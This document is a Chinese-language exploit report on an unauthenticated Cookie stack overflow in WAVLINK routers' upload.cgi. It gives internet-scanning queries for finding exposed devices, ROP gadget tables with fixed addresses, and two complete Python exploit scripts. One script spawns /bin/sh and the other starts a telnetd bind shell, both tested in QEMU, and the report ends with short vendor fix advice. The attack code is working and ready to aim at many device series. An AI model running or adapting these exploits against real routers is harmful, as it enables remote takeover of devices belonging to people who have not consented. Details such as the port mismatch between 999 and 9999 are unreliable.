# WAVLINK系列路由器 upload.cgi 通杀未授权RCE漏洞

## 概述

- **影响范围**: WAVLINK 系列多款路由器 — 经固件反编译横向对比，WN572、WN570H、WN573、WN529、WN530、WN531、WN535、WN536、WN551、WN557、NU516 等 **10 个以上系列** 的 `upload.cgi` 均使用了完全相同的无界 `strcpy` 拷贝逻辑，无一幸免
- **验证策略**: 由于涉及到的设备系列过多，逐一完成每个系列的 ROP 利用工作量过大且无必要——漏洞根因（`upload.cgi` strcpy 无长度校验）和利用思路（控制 libc 找 gadget 组合 RCE）完全一致。因此选取两台代表性设备进行完整验证：
  - **WL-WN572HP3-A** (MT7628, MIPS32 LE) 
  - **WN570H** (MIPS32 LE) — 二次独立复现
- **Web 服务器**: lighttpd (端口 80, CGI)
- **漏洞类型**: CGI Cookie 栈缓冲区溢出 → ROP 链 → 远程代码执行
- **攻击路径**: 未认证远程代码执行 (RCE)，无需登录！

两台设备同根同源但 ROP 策略截然不同，充分佐证该漏洞的通杀性——不同设备只需按各自 libc 适配 gadget 即可复现。

---

## 测绘

使用网络空间测绘平台搜索暴露在互联网上的受影响 WAVLINK 设备。

### 通用测绘语句

- **Fofa**: `body="WAVLINK" && body="upload.cgi"`
- **Shodan**: `"WAVLINK" "lighttpd"`
- **ZoomEye**: `app:"WAVLINK Router"`

### 各系列 Fofa 精准测绘

#### WN529系列

```
response:"WN529" OR header:"WN529" OR title:"WN529" AND (response:"WavLink" OR response:"WAVLINK" OR header:"Server: Wavlink")
```

![1780982729223](EXPLOIT_REPORT_WN570H/1780982729223.png)


#### WN530系列

```
response:"WN530" OR header:"WN530" OR title:"WN530" AND (response:"WavLink" OR response:"WAVLINK" OR header:"Server: Wavlink")
```

![1780982766747](EXPLOIT_REPORT_WN570H/1780982766747.png)


#### WN531系列

```
response:"WN531" OR header:"WN531" OR title:"WN531" AND (response:"WavLink" OR response:"WAVLINK" OR header:"Server: Wavlink")
```

![1780982803815](EXPLOIT_REPORT_WN570H/1780982803815.png)


#### WN535系列

```
response:"WN535" OR header:"WN535" OR title:"WN535" AND (response:"WavLink" OR response:"WAVLINK" OR header:"Server: Wavlink")
```

![1780982831225](EXPLOIT_REPORT_WN570H/1780982831225.png)


#### WN570系列

```
response:"WN570" OR header:"WN570" OR title:"WN570" AND (response:"WavLink" OR response:"WAVLINK" OR header:"Server: Wavlink")
```

![1780982879509](EXPLOIT_REPORT_WN570H/1780982879509.png)


#### WN572系列（含已验证的 WL-WN572HP3-A）

```
response:"WN572" OR header:"WN572" OR title:"WN572" AND (response:"WavLink" OR response:"WAVLINK" OR header:"Server: Wavlink")
```

![1780982909942](EXPLOIT_REPORT_WN570H/1780982909942.png)


#### WN573系列

```
response:"WN573" OR header:"WN573" OR title:"WN573" AND (response:"WavLink" OR response:"WAVLINK" OR header:"Server: Wavlink")
```

![1780982938913](EXPLOIT_REPORT_WN570H/1780982938913.png)

---

## 多系列反编译横向对比

各系列 `upload.cgi` 的反编译结果清楚表明，均使用 `strcpy` 直接将 `HTTP_COOKIE` 值拷贝至栈缓冲区，未做任何长度检查，代码逻辑高度一致。

### WN529系列

![1780976143284](EXPLOIT_REPORT_WN570H/1780976143284.png)


### WN530系列

![1780976200472](EXPLOIT_REPORT_WN570H/1780976200472.png)


### WN531系列

![1780935134474](EXPLOIT_REPORT_WN570H/1780935134474.png)


### WN535系列

![1780935202255](EXPLOIT_REPORT_WN570H/1780935202255.png)


### WN570H系列

![1780931674838](EXPLOIT_REPORT_WN570H/1780931674838.png)


### WN573系列

![1780931784925](EXPLOIT_REPORT_WN570H/1780931784925.png)


以上 6 个系列的反编译截图显示，代码逻辑完全一致——均无 `strncpy`/`snprintf` 等安全函数，可直接溢出。其他系列（WN536/551/557/NU516等）因数量太多不再逐一截图，但固件反编译结果同样证实了相同问题。下面选取 WN570H 和 WL-WN572HP3-A 两台设备，分别展示两种不同 ROP 策略的完整利用过程。

---

# 设备一：WN570H — 极简4跳 execve 拿 shell

### 涉及文件

| 文件 | 用途 |
|------|------|
| `lighttpd` | Web 服务器，HTTP 解析，CGI 转发 |
| `upload.cgi` | CGI 程序，栈溢出漏洞点 |
| `libuClibc-0.9.33.2.so` | uClibc，ROP gadget 来源 |

### Cookie 限制

| 条件 | 说明 |
|------|------|
| 不含 NULL (`0x00`) | C 字符串 `strcpy` 终止 |
| 不含 LF (`0x0A`) | HTTP header 行终止符 |
| 不含 CR (`0x0D`) | HTTP header 行终止符 |

ROP 链地址均不含上述非法字节。

---

## 漏洞分析

### 漏洞点: `upload.cgi`

`upload.cgi` 从 `HTTP_COOKIE` 环境变量读取数据时**未做长度检查**，直接 `strcpy` 拷贝到栈上固定大小缓冲区，导致栈溢出。攻击者通过构造超长 Cookie 值覆盖函数返回地址 (`$ra`)，劫持控制流。

### 保护检查

- **栈不可执行 (NX)**: 开启 — 必须使用 ROP
- **ASLR**: 关闭 — libc 基址 `0x2AB6A000` 固定，所有 gadget 地址永不变化
- **Stack Canary**: 无

---

## ROP 链设计

### Gadget 清单

| 名称 | 偏移 | 绝对地址 | 功能 |
|------|------|----------|------|
| **GADGET** | `0x28BE8` | `0x2AB92BE8` | 栈恢复: `lw $s0-$s4, $ra; jr $ra; addiu $sp, +0x30` |
| **MOVE_A1_A2** | `0xC264` | `0x2AB76264` | `move $a1, $a2; lw $ra, 0x84($sp); lw $s0, 0x80($sp); jr $ra; addiu $sp, +0x88` |
| **INADDR** | `0x3EBE4` | `0x2ABA8BE4` | `lw $a0, 0x18($sp); lw $ra, 0x24($sp); jr $ra` |
| **EXECVE** | `0xA8BC` | `0x2AB748BC` | `li $v0, 0xFAB; syscall` |
| **BINSH_STR** | `0x533F8` | `0x2ABBD3F8` | libc 内嵌的 `"/bin/sh"` 字符串 |

### 关键 Gadget 详解

#### ① GADGET — 函数调度器

`lw $s0, 0x18($sp); lw $s1, 0x1C($sp); lw $s2, 0x20($sp); lw $s3, 0x24($sp); lw $s4, 0x28($sp); lw $ra, 0x2C($sp); jr $ra; addiu $sp, +0x30`

**角色**: ROP 链的入口跳板。每次调用从栈加载 6 个寄存器（$s0-$s4, $ra），然后 `jr $ra` 跳转到下一个 gadget。栈帧 0x30 字节。

#### ② MOVE_A1_A2 — $a1 置零

`move $a1, $a2; lw $ra, 0x84($sp); lw $s0, 0x80($sp); jr $ra; addiu $sp, +0x88`

**角色**: 利用当前 `$a2`（寄存器值恰为 0，因调用上下文未赋值），`move $a1, $a2` 将 `$a1` 置零，满足 `execve` 的 `argv = NULL` 参数。栈帧 0x88 字节。

#### ③ INADDR — $a0 加载

`lw $a0, 0x18($sp); lw $ra, 0x24($sp); jr $ra; addiu $sp, +0x28`

**角色**: 从栈加载 `$a0` = `/bin/sh` 的 libc 地址。栈帧 0x28 字节。

#### ④ EXECVE — syscall 执行

`li $v0, 0xFAB; syscall`

**角色**: 直接触发 MIPS `syscall` 指令，系统调用号为 `0xFAB` (MIPS Linux 的 `execve`)。

### ROP 链

```
main return → GADGET → MOVE_A1_A2 → INADDR → EXECVE
```

| 步骤 | Gadget | 做什么 | $a0 | $a1 | $a2 |
|------|--------|--------|-----|-----|-----|
| 1 | GADGET | 设 $ra → MOVE_A1_A2 | — | — | — |
| 2 | MOVE_A1_A2 | $a1 = $a2 = 0, $ra → INADDR | — | 0 | 0 |
| 3 | INADDR | $a0 = "/bin/sh", $ra → EXECVE | BINSH | 0 | 0 |
| 4 | EXECVE | syscall(0xFAB) | BINSH | 0 | 0 |

链极简，4 跳完成 `execve("/bin/sh", NULL, NULL)`。

### 为什么能直接调 syscall

`EXECVE` gadget 位于 libc 内部，是某系统调用包装函数的正常代码路径。直接跳入 `li $v0, 0xFAB; syscall` 无需经过 PLT/GOT 解析，也不依赖任意函数调用栈帧，是纯 ROP 链最可靠的终端跳板。

---

## WN570H 攻击脚本

`exploit_execve_sh.py`:

```python
#!/usr/bin/env python3
"""
upload.cgi ROP exploit — execve("/bin/sh", NULL, NULL)
用法: python3 exploit_execve_sh.py [target_url]
"""

import struct
import sys
import socket

TARGET = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8080/cgi-bin/upload.cgi"

LIBC_BASE = 0x2AB6A000

GADGET           = LIBC_BASE + 0x28BE8   # lw s0-s4,ra; jr ra; addiu sp,+0x30
MOVE_A1_A2       = LIBC_BASE + 0xC264    # move $a1,$a2; lw $ra,sp+0x84; lw $s0,sp+0x80; jr ra; addiu sp,+0x88
INADDR           = LIBC_BASE + 0x3EBE4   # lw $a0,sp+0x18; lw $ra,sp+0x24; jr ra; addiu sp,+0x28
EXECVE_SYSCALL   = LIBC_BASE + 0xA8BC    # li $v0,0xFAB; syscall
BINSH_STR        = LIBC_BASE + 0x533F8   # "/bin/sh" in libc

p32 = lambda x: struct.pack("<I", x)


def build_payload():
    p = b""

    # cookie buffer start (sp+0x20)
    p += b"token=AAAAAA"                     # 12 bytes

    # junk padding 到 saved regs (offset 0x170)
    p += b"B" * (0x170 - 12)                 # 356 bytes

    # main saved regs (offset 0x170)
    p += p32(0x41414141)   # $s0
    p += p32(0x42424242)   # $s1
    p += p32(0x43434343)   # $s2
    p += p32(0x44444444)   # $s3
    p += p32(0x45454545)   # $s4
    p += p32(0x46464646)   # $s5
    p += p32(0x47474747)   # $s6
    p += p32(0x48484848)   # $s7
    p += p32(0x49494949)   # $fp
    p += p32(GADGET)        # $ra ← 劫持!

    # addiu sp,+0x1B8 gap
    p += b"C" * 0x18

    # ─── GADGET 帧 (0x30) ───
    p += p32(0x51515151)     # $s0
    p += p32(0x52525252)     # $s1
    p += p32(0x53535353)     # $s2
    p += p32(0x54545454)     # $s3
    p += p32(0x55555555)     # $s4
    p += p32(MOVE_A1_A2)     # $ra → MOVE_A1_A2

    # ─── MOVE_A1_A2 帧 (0x88) ───
    p += b"Y" * 0x80
    p += p32(0x59595959)
    p += p32(INADDR)          # $ra → INADDR

    # ─── INADDR 帧 (0x28) ───
    p += b"I" * 0x18
    p += p32(BINSH_STR)       # sp+0x18 → $a0 = "/bin/sh"
    p += p32(0xEEEEEEEE)
    p += p32(0xEEEEEEEE)
    p += p32(EXECVE_SYSCALL)  # sp+0x24 → $ra → syscall

    return p


def send_http_raw(payload):
    url = TARGET
    if url.startswith("http://"): url = url[7:]
    host, _, path = url.partition("/")
    path = "/" + path if path else "/"
    hostname, port = (host.split(":")[0], int(host.split(":")[1])) if ":" in host else (host, 80)

    body = b"dummy=upload"
    request  = b"POST " + path.encode() + b" HTTP/1.1\r\n"
    request += b"Host: " + hostname.encode() + b"\r\n"
    request += b"Cookie: " + payload + b"\r\n"
    request += b"Content-Type: application/x-www-form-urlencoded\r\n"
    request += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
    request += b"Connection: close\r\n\r\n" + body

    print(f"[*] 连接 {hostname}:{port}")
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(5)
    try:
        sock.connect((hostname, port))
        sock.sendall(request)
        response = b""
        while True:
            try:
                chunk = sock.recv(4096)
                if not chunk: break
                response += chunk
            except socket.timeout: break
        if response:
            print(f"[*] 响应 ({len(response)} bytes):")
            print(response[:500].decode(errors="replace"))
        else:
            print("[*] 无响应 (CGI crash 或 shell 已弹出)")
    except Exception as e:
        print(f"[!] 连接错误: {e}")
    finally:
        sock.close()


def main():
    payload = build_payload()
    null_pos = payload.find(b"\x00")
    safe = "OK" if null_pos == -1 else f"有 NULL 在 offset {null_pos}!"

    print(f"[*] Payload 大小: {len(payload)} bytes")
    print(f"[*] Null 检查: {safe}")
    print(f"[*] 目标: {TARGET}")
    print(f"[*] GADGET:           0x{GADGET:08X}")
    print(f"[*] MOVE_A1_A2:       0x{MOVE_A1_A2:08X}")
    print(f"[*] INADDR:           0x{INADDR:08X}")
    print(f"[*] EXECVE_SYSCALL:   0x{EXECVE_SYSCALL:08X}")
    print(f"[*] &/bin/sh (libc):  0x{BINSH_STR:08X}")
    print()

    if null_pos != -1:
        print(f"[!] Payload 含 null，终止!")
        return

    send_http_raw(payload)


if __name__ == "__main__":
    main()
```

---

## WN570H 攻击演示

### QEMU 模拟启动

```cmd
qemu-system-mipsel -M malta -cpu 24KEc -m 128M -kernel /emux/firmware/WN570H/kernel/vmlinux-3.18.109-malta-le -drive file=/emux/hostfs/hostfs-mipsel.ext2,format=raw -append "root=/dev/sda rw rootwait console=ttyS0,115200 EMUX=firmware/WN570H" -net nic,model=pcnet -net tap,ifname=tap0,script=no,downscript=no -object rng-random,filename=/dev/urandom,id=rng0 -device virtio-rng-pci,rng=rng0 -no-reboot -nographic -serial mon:stdio -monitor tcp:127.0.0.1:55555,server,nowait
```

成功模拟

![1780932942810](EXPLOIT_REPORT_WN570H/1780932942810.png)


### 调试过程

0x2AB748BC 进 syscall 前 $a0=BINSH, $a1=0, $a2=0, $v0=0xFAB

![1780931522616](EXPLOIT_REPORT_WN570H/1780931522616.png)

`execve` 直接替换当前 CGI 进程映像为 shell 进程。

成功触发

![1780931605510](EXPLOIT_REPORT_WN570H/1780931605510.png)

---

# 设备二：WL-WN572HP3-A 

**说明**: 此设备为首台验证设备。与 WN570H 不同，这台设备的 Cookie payload 有更严格的字节约束（所有字节 ≥ 0x20），且 ROP 链采用"写命令到 BSS + `system()` 执行"的策略，展示同一漏洞的不同利用路径。

### 涉及文件

| 文件 | 用途 |
|------|------|
| `lighttpd` | Web 服务器，HTTP 解析，CGI 转发 |
| `ioos` | 内部 RPC 服务，认证/会话管理 |
| `upload.cgi` | CGI 程序，栈溢出漏洞点 |
| `libc.so` | uClibc，ROP gadget 来源 |

### Cookie 限制总结

对 `lighttpd` 和 `ioos` 做反编译分析，追踪 Cookie 值从 HTTP 请求到 CGI 环境变量的完整路径。

#### lighttpd 侧

Cookie 经过 lighttpd 的以下处理链路：

1. `http_request_parse` 解析 HTTP 请求。**Header value（即 Cookie 值）不做字符级过滤**，仅 LF (0x0A) 和 CR (0x0D) 作为行终止符被处理，其余字节直接透传。
2. `http_header_request_append` 存储 header，无额外过滤。
3. `http_cgi_headers` 将 header 转为 CGI 环境变量。NAME 经过 `buffer_copy_string_encoded_cgi_varnames` 编码（如 `Cookie` → `HTTP_COOKIE`），但 **VALUE 原样传入 setenv，无任何编码或过滤**。

#### ioos 侧

ioos 内部也有相关佐证：

- `sub_4152A0` — JSON 序列化函数，逐字节检查 `< 0x20`，并将其转义为 `\u00XX`

![1780745993865](EXPLOIT_REPORT/1780745993865.png)


总结：

| 条件               | 来源                          | 说明                                          |
| ------------------ | ----------------------------- | --------------------------------------------- |
| 字节 ≥ 0x20        | HTTP 协议 + ioos `sub_4152A0` | 所有字节必须是 visible ASCII（`0x20`-`0x7E`） |
| 不含 LF (`0x0A`)   | lighttpd `http_request_parse` | LF 作为 HTTP header 行终止符                  |
| 不含 CR (`0x0D`)   | lighttpd `http_request_parse` | CRLF 同样终断 header 行                       |
| 不含 NULL (`0x00`) | C 字符串终止                  | NULL 会截断 Cookie 值                         |

> **与 WN570H 的对比**: 572HP3 多了一个 `字节 ≥ 0x20` 约束，意味着所有 ROP gadget 地址必须全部由可见 ASCII 范围的字节组成，限制了可用 gadget 的选择。

---

## 漏洞分析

### 漏洞点: `upload.cgi`

`upload.cgi` 在处理 HTTP Cookie 头时存在栈缓冲区溢出。攻击者通过构造超长 Cookie 值覆盖函数返回地址 (`$ra`)，从而劫持控制流。

#### 二进制保护检查

开启栈不可执行：

![1780746915824](EXPLOIT_REPORT/1780746915824.png)


libc.so 的基地址不会变，所有 ROP gadget 地址永远不变：

![1780746849583](EXPLOIT_REPORT/1780746849583.png)


漏洞点——从环境读取 Cookie 时无长度检验，导致栈溢出：

![1780748178116](EXPLOIT_REPORT/1780748178116.png)

---

## ROP 链设计

### 关键地址 (libc 基址 0x2AAAB000)

| 符号 | libc 偏移 | 来源 |
|------|-----------|------|
| `GADGET` | `0x77570` | `pthread_cond_timedwait` |
| `STORE_GADGET` | `0x23088` | `dlinfo` |
| `CLEARENV` | `0x802DC` | `getpid` |
| `SYSTEM` | `0x5A3F8` | `system` |
| `BSS` | — | libc .bss, 命令写入目标 |
| `ENVIRON` | — | `environ` 指针地址 |
| `NULL_BSS` | — | 全零 BSS, environ 重定向目标 |

### Gadget 详解 & ROP 角色

#### ① GADGET — 函数调用调度器

来源：`pthread_cond_timedwait` 的取消清理路径 @ `0x2AB22570`

![1780747613827](EXPLOIT_REPORT/1780747613827.png)

**ROP 角色**：链中唯一的 "函数调用器"。每次通过 `$t9` 调用目标函数（`getpid` / `system`），调用返回后 `sp += 0x70` 推进到下一个 `GADGET` 帧。

#### ② STORE_GADGET — 任意地址写入原语

来源：`dlinfo` 函数入口 @ `0x2AACE088`

![1780747644453](EXPLOIT_REPORT/1780747644453.png)

**ROP 角色**：内存写入引擎。利用 `sw $s2, 0($s1)` 每次写 4 字节到任意地址。执行后从当前帧自动加载下一次的 `s1`（写哪儿）、`s2`（写什么）、`$ra`（下一个仍是 STORE_GADGET），形成链式循环。共写入 10 次（9 次命令 + 1 次 environ 重定向）。

#### ③ CLEARENV (getpid) — 寄存器初始化

`getpid` 函数

**ROP 角色**：通过 `GADGET` 的 `jalr $t9` 调用。`getpid` 本身只返回 PID，但它执行后会把 `$s1/$s2` 设置为当前栈上的值（由 GADGET 帧的 saved registers 区域提供）。这样 STORE_GADGET 就有了第一次写入所需的 `s1 = BSS+0`、`s2 = CMD_WORD1`。

#### ④ SYSTEM — 命令执行

`system` 函数

**ROP 角色**：ROP 链最后一步。通过 `GADGET` 的 `jalr $t9` 调用 `system(BSS)`，BSS 里已经通过 9 次 STORE 写好 `/usr/sbin/telnetd -p999 -l /bin/sh  `。执行后不返回（`system` 内部 `execve`）。

---

### 命令写入: Store 链

命令: `/usr/sbin/telnetd -p999 -l /bin/sh  ` (36 字节 = 9 words, 尾随空格避免 null)

| Store | 写入地址 | 写入值 (LE) | 字符串 |
|-------|---------|-------------|--------|
| 1 | BSS+0  | `0x7273752F` | `/usr` |
| 2 | BSS+4  | `0x6962732F` | `/sbi` |
| 3 | BSS+8  | `0x65742F6E` | `n/te` |
| 4 | BSS+12 | `0x74656E6C` | `lnet` |
| 5 | BSS+16 | `0x702D2064` | `d -p` |
| 6 | BSS+20 | `0x20393939` | `999 ` |
| 7 | BSS+24 | `0x2F206C2D` | `-l /` |
| 8 | BSS+28 | `0x2F6E6962` | `bin/` |
| 9 | BSS+32 | `0x20206873` | `sh  ` |


### Environ 重定向

`system()` 内部调用 `posix_spawn("/bin/sh", argv, attrs, envp)`。`envp` 来自 `environ` 全局变量。

问题: GADGET epilogue 在 `getpid()` 返回后恢复 `$s0-$s7/$fp` 时覆盖了栈上的原环境变量数组，把 `environ[0]` 写成了 GP 寄存器值 `0x2ab552c0`（非空指针），导致 `posix_spawn` 可能访问坏指针。

用额外的 Store 帧修改 `environ` 指针本身:

```
Store 10: sw NULL_BSS → [ENVIRON]    // environ = &{0, 0, 0...} (空环境)
```

这样 `envp → {NULL}`，`posix_spawn` 得到一个空环境但不会崩溃。

### 完整 ROP 链布局

| 帧 # | 偏移 | 功能 | sp 变化 |
|------|------|------|---------|
| — | env_+0x154 | `$ra → GADGET` | — |
| 1 | env_+0x158 | `getpid()` + 设 s1/s2 | → 0x1C8 |
| Store 1-9 | env_+0x1C8~0x308 | 写 9 words 到 BSS | → 0x330 |
| Store 10 | env_+0x330 | `sw NULL_BSS → [ENVIRON]` | → 0x358 |
| System | env_+0x358 | `system(BSS)` | (不返回) |

---

## QEMU 模拟启动

```cmd
qemu-system-mipsel -M malta -cpu 24KEc -m 128M -kernel /emux/firmware/WN572HP3-A/kernel/vmlinux-3.18.109-malta-le -drive file=/emux/hostfs/hostfs-mipsel.ext2,format=raw -append "root=/dev/sda rw rootwait console=ttyS0,115200 EMUX=firmware/WN572HP3-A" -net nic,model=pcnet -net tap,ifname=tap0,script=no,downscript=no -object rng-random,filename=/dev/urandom,id=rng0 -device virtio-rng-pci,rng=rng0 -no-reboot -nographic -serial mon:stdio -monitor tcp:127.0.0.1:55555,server,nowait
```

---

## WL-WN572HP3-A 攻击脚本

`send_payload_v2.py`:

```python
import socket
import struct

TARGET = '127.0.0.1'
PORT = 20080

# ---- Addresses (libc base 0x2AAAB000) ----
GADGET       = 0x2AB22570  # libc + 0x77570  (pthread_cond_timedwait epilogue)
CLEARENV     = 0x2AB2B2DC  # libc + 0x802DC  (getpid — harmless, no side effects)
SYSTEM       = 0x2AB053F8  # libc + 0x5A3F8   (system)
STORE_GADGET = 0x2AACE088  # libc + 0x23088  (sw $s2, 0($s1); reload s1/s2/ra; sp+=0x28)
BSS          = 0x2AB4E070  # libc + 0xA3070  (libc .bss deep, writable, zero-guaranteed)
ENVIRON      = 0x2AB4E6F0  # libc + 0xA36F0  (&environ pointer in BSS)
NULL_BSS     = 0x2AB4E0A0  # libc + 0xA30A0  (BSS area confirmed all zeros)

# ---- Command (36 bytes = 9 stores, no nulls, all bytes >= 0x20) ----
# "/usr/sbin/telnetd -p999 -l /bin/sh  " → reverse shell on port 999
CMD_WORD1 = 0x7273752F  # "/usr" (2F 75 73 72)
CMD_WORD2 = 0x6962732F  # "/sbi" (2F 73 62 69)
CMD_WORD3 = 0x65742F6E  # "n/te" (6E 2F 74 65)
CMD_WORD4 = 0x74656E6C  # "lnet" (6C 6E 65 74)
CMD_WORD5 = 0x702D2064  # "d -p" (64 20 2D 70)
CMD_WORD6 = 0x20393939  # "999 " (39 39 39 20)
CMD_WORD7 = 0x2F206C2D  # "-l /" (2D 6C 20 2F)
CMD_WORD8 = 0x2F6E6962  # "bin/" (62 69 6E 2F)
CMD_WORD9 = 0x20206873  # "sh  " (73 68 20 20)

# ---- Payload Layout ----
# Chain: getpid → Store1..Store9 → Store10(environ fix) → system()

p  = b''
p += b'token='
p += b'A' * 334
p += struct.pack('<I', GADGET)
p += b'A' * 36

# ========== Frame 1: getpid() ==========
p += struct.pack('<I', CLEARENV)
p += b'A' * 8
p += b'A' * 4
p += b'A' * 20
p += b'AAAA'
p += struct.pack('<I', BSS + 0)
p += struct.pack('<I', CMD_WORD1)
p += b'AAAA' * 5
p += b'AAAA'
p += struct.pack('<I', STORE_GADGET)

# ========== Store 1: "/usr" → BSS+0 ==========
p += b'A' * 24
p += b'AAAA'
p += struct.pack('<I', BSS + 4)
p += struct.pack('<I', CMD_WORD2)
p += struct.pack('<I', STORE_GADGET)

# ========== Store 2: "/sbi" → BSS+4 ==========
p += b'A' * 24
p += b'AAAA'
p += struct.pack('<I', BSS + 8)
p += struct.pack('<I', CMD_WORD3)
p += struct.pack('<I', STORE_GADGET)

# ========== Store 3: "n/te" → BSS+8 ==========
p += b'A' * 24
p += b'AAAA'
p += struct.pack('<I', BSS + 12)
p += struct.pack('<I', CMD_WORD4)
p += struct.pack('<I', STORE_GADGET)

# ========== Store 4: "lnet" → BSS+12 ==========
p += b'A' * 24
p += b'AAAA'
p += struct.pack('<I', BSS + 16)
p += struct.pack('<I', CMD_WORD5)
p += struct.pack('<I', STORE_GADGET)

# ========== Store 5: "d -p" → BSS+16 ==========
p += b'A' * 24
p += b'AAAA'
p += struct.pack('<I', BSS + 20)
p += struct.pack('<I', CMD_WORD6)
p += struct.pack('<I', STORE_GADGET)

# ========== Store 6: "999 " → BSS+20 ==========
p += b'A' * 24
p += b'AAAA'
p += struct.pack('<I', BSS + 24)
p += struct.pack('<I', CMD_WORD7)
p += struct.pack('<I', STORE_GADGET)

# ========== Store 7: "-l /" → BSS+24 ==========
p += b'A' * 24
p += b'AAAA'
p += struct.pack('<I', BSS + 28)
p += struct.pack('<I', CMD_WORD8)
p += struct.pack('<I', STORE_GADGET)

# ========== Store 8: "bin/" → BSS+28 ==========
p += b'A' * 24
p += b'AAAA'
p += struct.pack('<I', BSS + 32)
p += struct.pack('<I', CMD_WORD9)
p += struct.pack('<I', STORE_GADGET)

# ========== Store 9: "sh  " → BSS+32 ==========
p += b'A' * 24
p += b'AAAA'
p += struct.pack('<I', ENVIRON)
p += struct.pack('<I', NULL_BSS)
p += struct.pack('<I', STORE_GADGET)

# ========== Store 10: environ redirect ==========
p += b'A' * 24
p += b'AAAA' * 3
p += struct.pack('<I', GADGET)

# ========== System Frame: system(BSS) ==========
p += b'A' * 36
p += struct.pack('<I', SYSTEM)
p += b'A' * 8
p += struct.pack('<I', BSS)
p += b'A' * 20
p += b'AAAA' * 9

# ---- Verify ----
BAD = False
for off, b in enumerate(p):
    if b < 0x20:
        print(f'[!] BAD BYTE 0x{b:02X} at offset {off} (0x{off:X})')
        BAD = True
if not BAD:
    print('[+] All bytes pass HTTP header value validation (>= 0x20)!')

print(f'[*] Payload size: {len(p)} bytes')
print(f'[*] GADGET   = 0x{GADGET:08X}')
print(f'[*] SYSTEM   = 0x{SYSTEM:08X}')
print(f'[*] STORE    = 0x{STORE_GADGET:08X}')
print(f'[*] BSS      = 0x{BSS:08X}')
print(f'[*] CMD: /usr/sbin/telnetd -p999 -l /bin/sh')

# ---- Send ----
request = (
    b'GET /cgi-bin/upload.cgi HTTP/1.1\r\n'
    b'Host: 127.0.0.1\r\n'
    b'Cookie: ' + p + b'\r\n'
    b'Connection: close\r\n'
    b'\r\n'
)

print(f'[*] Sending {len(request)} bytes...')

sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
sock.settimeout(5)
try:
    sock.connect((TARGET, PORT))
    sock.sendall(request)
    resp = sock.recv(4096)
    status_line = resp.split(b'\r\n')[0].decode(errors='replace')
    print(f'[*] Status: {status_line}')
except Exception as e:
    print(f'[-] Error: {e}')
finally:
    sock.close()

import time
time.sleep(1)
print('[*] Trying telnet 127.0.0.1:9999...')
try:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(3)
    s.connect(('127.0.0.1', 9999))
    s.sendall(b'id\n')
    resp = s.recv(1024)
    print(f'[+] SHELL: {resp.decode(errors="replace")}')
    s.close()
except Exception as e:
    print(f'[-] Shell check: {e}')
```

---

## WL-WN572HP3-A 攻击演示

首先模拟器启动固件

![1780748697255](EXPLOIT_REPORT/1780748697255.png)


固件的 shell 里面，没有起来一个 telnetd 进程

![1780748722833](EXPLOIT_REPORT/1780748722833.png)


运行利用脚本

![1780748867446](EXPLOIT_REPORT/1780748867446.png)


此时多了一个 telnetd 进程，漏洞利用成功

![1780748885752](EXPLOIT_REPORT/1780748885752.png)


反向 shell 建立成功

---

## 两设备对比总结

| 项目 | WN570H | WL-WN572HP3-A |
|------|--------|---------------|
| **libc 基址** | `0x2AB6A000` | `0x2AAAB000` |
| **Cookie 约束** | 无 NULL/LF/CR | 无 NULL/LF/CR，且所有字节 ≥ 0x20 |
| **ROP 策略** | 极简 4 跳 `execve("/bin/sh")` | 链式写命令 + `system()` 调 telnetd |
| **Payload 大小** | ~356 字节 | ~966 字节 |
| **利用效果** | CGI 进程替换为 shell | 后台开启 telnetd (port 999)，连入即 shell |

两台设备同根同源（`upload.cgi` 未做长度校验），但因 libc 版本、Cookie 传递路径的细微差异，最终 ROP 链的形态截然不同。这恰好印证了该漏洞的通杀本质——漏洞点一致，利用思路一致（控制 libc 拿 gadget 组合 RCE），只是因设备环境不同而适配不同的 ROP 链。其余系列（WN529/530/531/535/536/551/557/NU516 等）只需按各自 libc 偏移适配 gadget 即可复现。

---

## 修复建议

鉴于多款 WAVLINK 固件中 `upload.cgi` 存在**相同的无界拷贝问题**，建议厂商对全系列固件统一修复：

1. **限制 Cookie 长度**: 所有型号 `upload.cgi` 中使用 `strncpy` / `snprintf` 替代无界拷贝，设定合理的 Cookie 最大长度
2. **开启栈保护**: 全系列编译时加 `-fstack-protector-all`
3. **开启 ASLR**: 当前 `randomize_va_space = 0`，应设为 `2`，使 libc 基址随机化
